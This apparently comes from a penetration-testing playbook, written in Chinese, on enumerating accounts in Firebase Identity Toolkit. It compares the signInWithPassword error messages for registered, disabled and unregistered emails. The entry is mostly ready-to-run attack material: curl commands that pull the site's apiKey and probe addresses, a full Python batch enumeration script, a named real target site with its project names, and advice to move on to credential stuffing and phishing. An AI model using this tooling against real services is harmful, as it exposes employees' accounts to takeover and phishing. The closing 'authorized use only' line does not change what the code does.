# Firebase Identity Toolkit 三态邮箱枚举（signInWithPassword，无 App Check / 无 reCAPTCHA）

与通用条目 ID 1201（EMAIL_NOT_FOUND vs INVALID_PASSWORD，需 App Check token）的差异：
本条目标项目**不强制 App Check**，且返回**三态**——未注册 / 已注册启用 / 已注册禁用，
其中 `USER_DISABLED` 可直读账号封禁状态；判别文案换成 reCAPTCHA 相关。

## 前置条件

1. 从目标前端 bundle 取得 Firebase Web apiKey（公开值，不是机密凭据）。SPA 常见形态：
   ```bash
   curl -s --noproxy '*' https://<portal-host>/ | grep -oE '/_astro/config\.[A-Za-z0-9_-]+\.js'
   curl -s --noproxy '*' https://<portal-host>/_astro/config.<hash>.js | grep -oE 'AIza[0-9A-Za-z_-]{35}'
   # 或直接找 /firebase-config.json、window.__FIREBASE_CONFIG__
   ```
2. **不需要**任何账号、Cookie、idToken、reCAPTCHA token、`X-Firebase-AppCheck`。
3. 执行机能出网到 `identitytoolkit.googleapis.com`（国内直连常不可达，换可用出口；直连与代理不要混用以免回显不一致）。
4. 只发**错口令**，不注册、不发送重置邮件、不加锁；每请求间隔 ≥1s，单域候选控制在几十个量级。

## 判别表（核心）

| message | 含义 |
|---|---|
| `MISSING_RECAPTCHA_TOKEN : reCAPTCHA token is missing` | 邮箱**已注册且启用**（服务端在验密码前先要求人机校验） |
| `USER_DISABLED` | 邮箱**已注册但账号被禁用**（可直接读出封禁状态） |
| `INVALID_LOGIN_CREDENTIALS` | **未注册**（也可能是已注册但口令错且项目已开枚举保护 → 见失败原因 1） |
| `EMAIL_NOT_FOUND` | 未注册（老项目文案） |
| `INVALID_PASSWORD` | 已注册（老项目文案） |
| `OPERATION_NOT_ALLOWED` / `PASSWORD_LOGIN_DISABLED` | 项目关了密码登录，改试 `accounts:createAuthUri`（看 registered 字段） |
| HTTP 200 + idToken | 口令正确，直接登录成功（枚举结束，转入认证后测试） |
| 429 / TOO_MANY_ATTEMPTS_TRY_LATER | 触发 Auth 风控，降速或停 |

## 手工复现（curl）

```bash
K=<Firebase Web apiKey>
URL="https://identitytoolkit.googleapis.com/v1/accounts:signInWithPassword?key=$K"

# ① 阴性对照：随机不存在邮箱 → 期望 INVALID_LOGIN_CREDENTIALS
curl -s --noproxy '*' -X POST "$URL" -H 'Content-Type: application/json' \
  --data-binary '{"email":"probe-nonexist-9917@example.com","password":"x","returnSecureToken":true,"clientType":"CLIENT_TYPE_WEB"}'

# ② 阳性对照：自有已知注册且启用的邮箱 → 期望 MISSING_RECAPTCHA_TOKEN
curl -s --noproxy '*' -X POST "$URL" -H 'Content-Type: application/json' \
  --data-binary '{"email":"<your-test-account>@example.com","password":"wrongpass","returnSecureToken":true,"clientType":"CLIENT_TYPE_WEB"}'

# ③ 内部邮箱探测 → 观察 MISSING_RECAPTCHA_TOKEN / USER_DISABLED
curl -s --noproxy '*' -X POST "$URL" -H 'Content-Type: application/json' \
  --data-binary '{"email":"admin@<corp-domain>","password":"x","returnSecureToken":true,"clientType":"CLIENT_TYPE_WEB"}'
```

判据：①② 两者回显必须**可区分**，oracle 才成立；③ 逐候选输出三态分类。

## 批量脚本

```python
#!/usr/bin/env python3
# Firebase Identity Toolkit 三态邮箱枚举（无 App Check）
import argparse, json, sys, time, urllib.error, urllib.request

ENDPOINT = "https://identitytoolkit.googleapis.com/v1/accounts:signInWithPassword"

def probe(key, email, timeout=20):
    body = json.dumps({
        "email": email,
        "password": "x",           # 故意错口令：不登录、不加锁
        "returnSecureToken": True,
        "clientType": "CLIENT_TYPE_WEB",
    }).encode()
    req = urllib.request.Request(f"{ENDPOINT}?key={key}", data=body,
                                 headers={"Content-Type": "application/json"}, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode()
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode()

def classify(code, resp):
    if code == 200:
        return "LOGIN_OK"
    if "MISSING_RECAPTCHA_TOKEN" in resp:
        return "REGISTERED_ENABLED"
    if "USER_DISABLED" in resp:
        return "REGISTERED_DISABLED"
    if "INVALID_LOGIN_CREDENTIALS" in resp:
        return "NOT_REGISTERED"
    if "EMAIL_NOT_FOUND" in resp:
        return "NOT_REGISTERED"
    if "INVALID_PASSWORD" in resp:
        return "REGISTERED_ENABLED"
    if "TOO_MANY_ATTEMPTS" in resp:
        return "RATE_LIMITED"
    if "OPERATION_NOT_ALLOWED" in resp or "PASSWORD_LOGIN_DISABLED" in resp:
        return "PASSWORD_LOGIN_OFF"
    return "UNKNOWN"

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--key", required=True, help="Firebase Web apiKey（前端公开值）")
    ap.add_argument("--domain", default="", help="只给本地部分时自动拼接的域名")
    ap.add_argument("--candidates", required=True, help="一行一个邮箱或本地部分")
    ap.add_argument("--delay", type=float, default=1.5)
    a = ap.parse_args()

    with open(a.candidates, encoding="utf-8") as f:
        cands = [x.strip() for x in f if x.strip()]

    for c in cands:
        email = c if "@" in c else (f"{c}@{a.domain}" if a.domain else c)
        code, resp = probe(a.key, email)
        tag = classify(code, resp)
        print(f"[{tag}] {email} -> HTTP {code} {resp[:200]}", flush=True)
        if tag == "RATE_LIMITED":
            print("!! 触发 Auth 风控，停止", file=sys.stderr)
            return 2
        time.sleep(a.delay)

if __name__ == "__main__":
    sys.exit(main())
```

```bash
python3 firebase_signin_three_state_enum.py --key <apiKey> --domain <corp-domain> --candidates mails.txt --delay 1.5
```

## 本目标实测配置（项目归属）

- prod：`affiliates.metawin.com`，项目 `arena-affiliate`，Web apiKey 见前端 `/_astro/config.<hash>.js`
- QA：`qa.affiliates.metawin.com`，项目 `arena-affiliates-qa`，另一把独立 apiKey
- 两套项目都未强制 App Check；返回型态一致（三态可区分）

## 失败常见原因

1. **所有邮箱（含内部域）都回 `INVALID_LOGIN_CREDENTIALS`** → 项目已开启 Email Enumeration Protection，
   此 oracle 失效；先用自有已注册账号做阳性对照确认，再改试 `accounts:createAuthUri`（看 `registered`）。
2. **全部 401 `Firebase App Check token is invalid`** → 该项目强制 App Check，需真实浏览器换 token（见 ID 1201）。
3. **邮箱域猜错** → 用前端 config / 官网 / 领英的公开组织域，不要凭空拼。
4. **频率过高** → 429 / 统一文案，降速到 ≥1.5s 并减小候选量。
5. **命中但无后续价值** → 本漏洞只产出目标清单，不产出凭证；拿到清单后应转向撞库（注意锁定策略）、
   钓鱼面或该平台的密码重置链路，别在本接口上继续加压。

## 安全边界

只用错口令单向查询，无副作用（不注册、不发信、不触发锁定）；命中的真实员工邮箱在报告与库中脱敏
（`a****@corp.tld`），不落明文。仅用于授权评估。